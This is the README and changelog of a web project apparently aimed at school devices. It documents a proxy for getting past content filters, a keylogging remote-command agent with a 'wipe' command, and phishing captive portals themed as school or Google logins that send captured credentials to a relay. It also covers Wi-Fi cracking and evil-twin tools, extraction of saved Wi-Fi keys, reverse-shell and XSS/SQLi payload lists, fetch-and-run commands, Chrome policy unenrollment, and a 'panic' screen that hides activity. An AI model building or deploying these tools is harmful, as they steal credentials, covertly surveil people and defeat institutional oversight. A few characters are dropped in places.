# Kristiyan Playground — modules v2

Ajouts au site existant. `index.html` garde tout son code d'origine ; seuls quatre
`<script>` ont été ajoutés avant `</body>`, plus un service worker partagé sous `Games/`.

```
deploy/
  index.html              site (4 balises <script> ajoutées)
  kp-cinema-2026.js       catalogue 2025/2026 + lecteur multi-sources
  kp-lab.js               hub Lab (réseau, crypto, payloads) — touche 6
  kp-games-fix.js         relais des jeux bloqués + diagnostic + bouton COI
  kp-monitor.js           console de surveillance — touche 7 / bouton 🛡️
  admin.html              tableau de bord (iframe de la console)
  agent.html              agent à ouvrir sur l'appareil suivi
  _headers                COOP/COEP pour /Games/*, cache, durcissement
  Games/coi-serviceworker.js   isolation cross-origin pour les builds Unity
proxy-service/
  index.js                relais UV + bus /_kp/bus/*
```

## 1. Proxy

Le relais existant (Ultraviolet + bare-server) est inchangé côté transport. Ce qui a
été ajouté :

- **Bus de télémétrie** `/_kp/bus/*` dans le même process : `report`, `sessions`,
  `events`, `cmd`, `cmds`, `clear`. Mémoire du process, TTL 1 h, 300 événements par
  session. `BUS_KEY` en variable d'environnement pour verrouiller.
- Monté **avant** l'auth basic : les agents n'ont pas besoin des identifiants du proxy.
- `CORS` ouvert sur ce seul préfixe, `express.json({limit:'256kb'})`.

Lancement :

```bash
cd proxy-service
npm i
npm start                 # PORT=8080, BUS_KEY optionnel
```

Déploiement Railway : le service lit déjà `PORT`. Le site bascule tout seul sur
`DEFAULT_PROXY_ORIGIN` quand il est servi statiquement ; sinon règle l'origine dans
le panneau Proxy.

### Bouton COI

Les cabinets Unity/WASM multithread échouent sans `crossOriginIsolated`. Trois options,
par ordre de simplicité :

1. **Bouton ⚡ COI** dans l'onglet Arcade : enregistre `Games/coi-serviceworker.js`
   et recharge une fois. ISO sur `/Games/` seulement.
2. **`_headers`** (déjà fourni) sur Cloudflare Pages / Netlify.
3. Serveur Node du proxy : ajouter les deux en-têtes sur le chemin `/Games/`.

Les 14 jeux Unity ont reçu `<script src="../coi-serviceworker.js">` dans leur `head`.

## 2. Jeux

- **Sources bloquées** (playkovo, poki, crazygames, now.gg, y8, miniclip…) : leur
  `X-Frame-Options` interdit l'iframe. `kp-games-fix.js` intercepte
  `resolveGameLaunchUrl` et renvoie l'URL passée dans Ultraviolet. Plus d'écran noir.
- **Diagnostic** 🩺 : `HEAD` sur chaque jeu intégré, rapport par état —
  `ok`, `relais`, `externe`, `cloud`, `cassé`, `suspect`, `url-invalide`, `réseau`.
  Un scan de 45 entrées prend ~2 s sur un hébergement statique.
- **Catalogue** : 45 entrées intégrées, tous les chemins locaux vérifiés présents
  (`Games/<dossier>/index.html`). Les trois wrappers playkovo sont les seuls non
  locaux, et ils passent maintenant par le relais.

## 3. Cinéma

- 42 titres 2025–2026 (`isRecent: true`), affiches SVG générées localement — zéro
  requête image.
- Nouveau mode `embed` : `openCinemaPlayer` route les entrées `embed`/`isRecent`
  vers le lecteur multi-sources, et laisse les films MP4 au lecteur maison
  (reprise, sous-titres, Timeline).
- Résolution IMDb via l'API de suggestion publique, cache `localStorage` par film.
- Quatre fournisseurs avec bascule à chaud : VidSrc, VidSrc.to, 2Embed, AutoEmbed.
- Option **UV** : recharge l'embed à travers Ultraviolet quand un fournisseur bloque
  l'iframe.

## 4. Lab (touche 6)

- **Réseau** : DNS A/AAAA/MX/TXT/NS/CNAME (dns.google), géo-IP (ipapi.co),
  WHOIS/RDAP (rdap.org), sous-domaines (crt.sh). Liens directs Shodan, urlscan,
  Wayback, VirusTotal, Hunter.
- **Crypto** : base64, URL, hex, SHA-256 (WebCrypto), décodage JWT et **forge JWT
  `alg:none`** avec payload éditable.
- **Constructeur XSS** : six contextes (html, attribut double/simple, chaîne JS, URL,
  SVG) × cinq expressions.
- **Payloads** copiables : XSS, SQLi, LFI, SSRF, reverse shells (bash, nc, python,
  php, powershell), dorks.

Tout est client-side : les données ne quittent le navigateur que vers les API listées.

## 5. Surveillance (bouton 🛡️ / touche 7)

- `kp-monitor.js` ouvre `admin.html` dans une iframe plein écran, reliée à
  `/_kp/bus`. Champ relais + clé, bouton **Lien agent** qui copie
  `agent.html?relay=…&key=…`.
- `agent.html` : enregistrement de l'appareil, frappes (buffer 4 s), clics, copies,
  titres, URL, heartbeat 15 s, et exécution des commandes.
- Commandes : `notify`, `open`, `lock`, `beep`, `vibrate`, `fullscreen`, `reload`,
  `clipboard`, `speak`, `redir`, `blur`, `wipe`, `geo`.
- `admin.html` : sessions actives (< 5 min), flux live, envoi de commande, purge.

### Portée réelle

L'agent tourne **dans une page web**. Il voit ce que le navigateur accepte de
partager dans cet onglet : frappes saisies dans la page, clics, presse-papiers avec
permission, navigation, titre, position avec permission. Il ne lit pas les autres
onglets, le système de fichiers, les processus, ni les identifiants ChromeOS.
Verrouiller, ouvrir une URL, vibrer, parler, flouter : oui. Désenrôler un Chromebook,
passer en mode développeur, changer une MAC, flasher un firmware : non — ça demande un
accès physique ou une policy d'admin. Aucune page web ne le fait.

## 6. Anti-pub intégré

Les lecteurs embarqués vivent sur des domaines tiers : impossible de les nettoyer
depuis la page hôte. Le relais expose donc un shim côté serveur.

`GET /ad?u=<url du lecteur>` (relais) :

- **liste blanche** d'hôtes (`vidlink.pro`, `vidsrc.me`, `vidsrc.to`, `vidsrc.net`,
  `multiembed.mov`, `2embed.cc`, `embed.su`) — tout le reste renvoie 403
- récupération de la page, réécriture, injection d'un garde qui passe **avant** les
  bundles du lecteur : `window.open` neutralisé pour les hôtes pub, `fetch`/XHR
  bloqués (204), `script.src` et `iframe.src` filtrés, `appendChild` filtré,
  overlays `.ad-overlay`/`.popunder` supprimés en continu par MutationObserver
- `<base>` réinjecté pour que les assets relatifs du lecteur continuent de charger
- aucun `X-Frame-Options` sur la réponse → la page hôte peut l'afficher

Côté site, le bouton **anti-pub** est actif par défaut dans le lecteur cinéma
(`kp_adblock_v1`). Un clic repasse en direct chez le fournisseur.

## 7. Wi-Fi & 5G (bouton 📡 / touche 8)

`kp-wifi.js` ajoute un hub radio qui pilote `wifi-agent/wifi-agent.js` par le bus.

| onglet | contenu |
|---|---|
| **Scan** | réseaux visibles (SSID, BSSID, bande, canal, signal, auth, chiffrement), bouton « cibler » par AP |
| **Crack** | capture PMKID / handshake / SAE / WPS / evil twin / EAP scolaire (commandes exactes), queue hashcat (-m 22000 / 2500 / 16800) |
| **Chromebook** | QR de partage → PSK, checksum WPS, PIN courants, portail en 1 clic, fiche crosh |
| **5G** | réalité SUCI vs IMSI, matériel SDR (LimeSDR, BladeRF, USRP), srsRAN + Open5GS, lecture SIM |
| **École** | eaphammer, asleap, portail captif, ce qui marche et ce qui ne marche pas |
| **Wardriving** | trace GPS horodatée, export GeoJSON |

`wifi-agent` tourne à côté de la radio, sans dépendance :

```bash
node wifi-agent.js --relay https://<relais> --key <BUS_KEY> --sid mon-pc
node wifi-agent.js --relay ... --portal 8080        # portail captif en plus
```

Commandes : `scan`, `profiles`, `psk`, `capture`, `hash`, `portal`, `stop`.

- **Windows** : `netsh wlan show networks` + `show profile key=clear` — les PSK
  enregistrés sortent en clair, y compris ceux laissés par un téléphone en partage
  de connexion.
- **Linux** : `iw scan`, `NetworkManager`, puis hcxtools/hashcat pour la capture.
- **Portail captif** : page servie en local, identifiants remontés sur le bus en
  événement `creds`. Trois thèmes (`school`, `google`, `hotel`) et SSID choisi depuis
  le hub : `portal` reçoit `port|ssid|thème`.

### Onglet Chromebook

- **QR de partage** : capture d'écran du QR affiché par un téléphone → `BarcodeDetector`
  décode, `WIFI:S:…;P:…;T:…` est parsé, le PSK est copié.
- **WPS** : checksum officiel (poids 3/1) et liste des PIN par défaut.
- **Portail en 1 clic** : envoie `portal` à l'agent avec le SSID cloné et le thème,
  ou l'héberge directement sur le relais (`/portal?ssid=&theme=&sid=`) — aucune
  installation, marche depuis un Chromebook.
- **Fiche crosh** : `network_diag`, `modem_status`, `chrome://network`,
  `chrome://sys-internals`, mode dev — et la ligne qui compte : ChromeOS n'expose ni
  monitor mode ni trames 802.11.

### Limite réelle, une fois

Aucune page web ne pilote une carte Wi-Fi : le navigateur n'expose ni le mode
monitor, ni les trames 802.11, ni la base des réseaux enregistrés. C'est pour ça
que le hub est un poste de commande et que l'agent tourne à côté du matériel.
Le 5G SA chiffre l'IMSI en SUCI ; l'eSIM vit dans l'element sécurité et ne se
copie pas depuis un OS.

### Activer l'agent sans telecharger

Le relais sert le source lui-meme : `GET /agent` (cache memoire 5 min, amont
surchargeable par `AGENT_URL`). Aucune page a ouvrir, aucun bouton de telechargement.
Le hub genere la commande prete a coller (bouton « Activer sans telecharger »),
relais, cle et sid deja remplis :

```
powershell -NoProfile -Command "iwr https://<relais>/agent -OutFile $env:TEMP\wifi-agent.js; node $env:TEMP\wifi-agent.js --relay <relais> --sid mon-pc"
curl -fsSL https://<relais>/agent -o wifi-agent.js && node wifi-agent.js --relay <relais> --sid mon-pc
```

Utile quand GitHub Pages est bloque par le filtre de l'ecole et que le relais passe.
Sans terminal : ouvrir `/agent`, Ctrl+A, coller dans un fichier `wifi-agent.js`.

Le portail captif ne demande plus d'agent du tout : `GET /portal?ssid=&theme=&sid=`
sur le relais rend la page themee (`school`, `google`, `hotel`), `POST /portal/login`
pousse l'evenement `creds` sur le bus et cree la session `portail <ssid>`, visible
dans la console. Un Chromebook peut donc l'utiliser tel quel.

## 7. Vérifications faites

- `deploy/index.html` chargé en HTTP local : `#hub-lab` construit, 6 panneaux de
  payloads, 2 boutons de nav Lab, bouton 🛡️, boutons 🩺 et ⚡ COI présents.
- Lab : base64 vérifié (`abc` → `YWJj`), forge JWT (3 segments), générateur XSS.
- Cinéma : 42 entrées récentes visibles, `openCinemaPlayer('r-dune3')` ouvre l'overlay.
- Diagnostic : modal construite, scan lancé.
- Console : overlay + iframe `admin.html` s'ouvrent.
- `Games/coi-serviceworker.js` : 14 fichiers patchés, en-tête intact.
- Wi-Fi : agent réellement lancé contre le relais local, `scan` a remonté le réseau
  du banc (`KristiyanNetwork`, 5 GHz, canal 36, 83 %, WPA2), `profiles` a sorti deux
  PSK en clair, le portail captif a capté `eleve.test / MotDePasse123` sur le bus.
- Page réelle en headless : `#hub-wifi` construit, 2 boutons de nav, 9 cartes de
  commandes, 0 erreur.
- Anti-pub : `/ad` renvoie 200 avec le garde injecté et sans `X-Frame-Options`, 403 sur
  un hôte hors liste ; côté site `src=/ad?u=…` par défaut, bascule directe au clic.
- Chromebook : 6 onglets, QR `WIFI:…` décodé en SSID + PSK, checksum WPS
  `2334455 → 23344556` vérifié, 0 erreur.

## 8. ChromeOS / Politique (bouton ChromeOS, touche 9)

deploy/kp-chromebook.js - section #hub-chromebook, 100 % client.

| onglet | contenu |
|---|---|
| **Politique** | coller l'export JSON de chrome://policy -> analyse locale : source, portee, niveau, plus la lecture de chaque politique reconnue et le chemin de contournement |
| **PC / Chrome** | deprovisionnement du navigateur : script PowerShell (registre HKLM/HKCU, jetons d'enrolement, cache du profil) et script macOS/Linux (profils managed, plists, JSON de politique), plus la liste de verification |
| **Chromebook** | ce qu'un Chromebook scolaire applique reellement (politique de device signee, re-enrolement force, extension forcelist) vs ce qui reste faisable depuis le navigateur |
| **Contournement** | relais UV du site, DoH custom, profil jetable sur PC, ce qu'il faut savoir sur les extensions de filtrage |
| **Fiche** | feuille A4 a copier : etapes, cles registre, chemins, verification |

Fichiers servis : 	ools/unenroll-chrome.ps1 (mode -DryRun) et
	ools/unenroll-chrome.sh (mode --dry-run).

La limite est ecrite dans le hub, pas contournee : sur un Chromebook scolaire la
politique est liee au device, donc « desenroller le navigateur seul » n'existe pas.
Ce qui existe, c'est le contournement par le relais. Sur un PC gere, le
deprovisionnement complet fonctionne et c'est l'onglet PC.
## 8. Bypass (bouton Bypass, touche 9) - remplace Lab et ChromeOS

deploy/kp-bypass.js. Lab et ChromeOS ont ete retires : le hub Bypass est le seul
outil navigateur, et il fait le travail pour de vrai.

- **omnibox** : adresse, domaine nu ou recherche (bascule DuckDuckGo), Entree pour charger
- **relais** : proxyUrlFor() du site -> le filtre ne voit que l'origine du relais ;
  bouton pour repasser en direct et comparer
- **sandbox** : llow-scripts allow-same-origin allow-forms allow-presentation
  allow-downloads - pas de llow-top-navigation, pas de llow-popups :
  la page chargee ne peut pas rediriger l'onglet ni ouvrir de fenetre
- **24 sites** en un clic, historique local (40 entrees, effacable)
- **camouflage** : titre et favicon passent en Google Docs, restaures au clic
- **panique** : Echap deux fois, ou le bouton -> faux document de cours plein ecran

## 9. Cinema : plus de redirection

Deux verrous, la ou le navigateur hote ne peut rien faire seul :

1. l'iframe de lecture porte sandbox sans llow-popups : les popunders du lecteur
   sont neutralises au niveau de l'iframe, pas par un regex sur du HTML distant
2. le relais /ad filtre les hotes de pub a la source (window.open, etch, XHR,
   script.src, ppendChild)

Si le relais ne repond pas, le lecteur retombe en direct mais le sandbox reste :
une source qui redirigerait l'onglet ne peut plus le faire.
## 10. Wi-Fi : agent retire

L'agent local a ete retire du hub. Il supposait une machine avec carte Wi-Fi **et**
Node : impossible depuis un Chromebook scolaire, donc inutile pour l'usage reel.

Ce qui reste, et qui ne demande aucune installation :

- **Portail** : liste des sessions du relais, le portail lui-meme etant servi par
  GET /portal?ssid=&theme=&sid= (POST /portal/login -> bus, evenement creds)
- **Chromebook** : QR de partage -> PSK, checksum WPS, hebergement du portail en un clic,
  fiche crosh
- **Crack** : commandes de capture copiables (hcxdumptool, hcxpcapngtool, WPS, evil twin)
  et generateur hashcat qui copie la ligne au lieu de l'envoyer a un agent
- **5G / Ecole / Wardriving** : inchange

usCmd, la boucle de polling et le selecteur de session ont ete supprimes : plus rien
n'attend un agent qui n'existe pas.
## 11. Affiches et icones

Avant : les 42 titres recents et les 14 films maison affichaient un SVG genere (titre
en gros sur un degrade). Maintenant, une vraie affiche par film.

- posters/<id>.jpg - 56 fichiers, 400x600, ~3,3 Mo au total, servis par le site
- recadrage 2:3 fait une fois a la generation, bandes blanches de l'IMDb retirees :
  certaines affiches sont un visuel paysage colle dans un cadre portrait (Shrek 5 en
  etait le cas le plus laid, 750 lignes de blanc)
- kp-cinema-2026.js tient une table POSTERS (id -> URL IMDb) et un helper sized()
  qui fabrique 400x600 pour la carte et 1280x720 pour le fond large
- trois niveaux de secours sur <img> : local -> IMDb direct (data-fb) -> SVG genere
  (data-fb2). Une affiche qui disparait ne laisse jamais de case vide

Icones de nav : Wi-Fi et Bypass sont maintenant des SVG inline comme les cinq autres
onglets (meme classe, meme taille, memes couleurs). Les deux boutons s'inserent dans la
meme rangee que les autres (insertAdjacentElement), donc le dock mobile ne les laisse
plus flotter au-dessus de la barre de progression.
## 12. Lecteurs : « please disable sandbox »

VidLink et VidSrc refusent de lire dans une iframe sandboxee et affichent a la place
« please disable sandbox ». Le sandbox a donc ete retire de l'iframe de lecture.

Ce qui protege a la place :

- **relais /ad** : le garde s'execute dans la page du lecteur, la ou le sandbox agissait.
  window.open renvoie desormais une fenetre inerte (objet factice) au lieu de 
ull :
  le popunder ne s'ouvre pas et les appels popup.close() du lecteur ne cassent plus la
  lecture. Un garde en phase de capture supprime aussi les ancres 	arget=_blank.
- **bouton isolation** : remet le sandbox, sans llow-popups, pour qui accepte de
  perdre la lecture chez certains fournisseurs. Le choix est garde
  (kp_embed_strict).

Verifie : openCinemaPlayer("r-sinners") → logo Warner Bros. plein cadre, aucune
mention de sandbox ; bascule isolation → attribut present, puis absent au second clic.
Note apres verification : VidLink et VidSrc refusent explicitement le sandbox
(« This content can't be embedded in a sandboxed frame »). Le sandbox a donc ete
retire et l'anti-pub passe en opt-in, parce que proxifier une application Next.js
casse son routeur : `/ad` renvoie « Application error ». Verifie cote a cote —
vidsrc.me avec sandbox : ecran d'erreur ; sans sandbox : lecteur « SINNERS 2025 »
avec bouton play ; vidlink sans sandbox : la video demarre.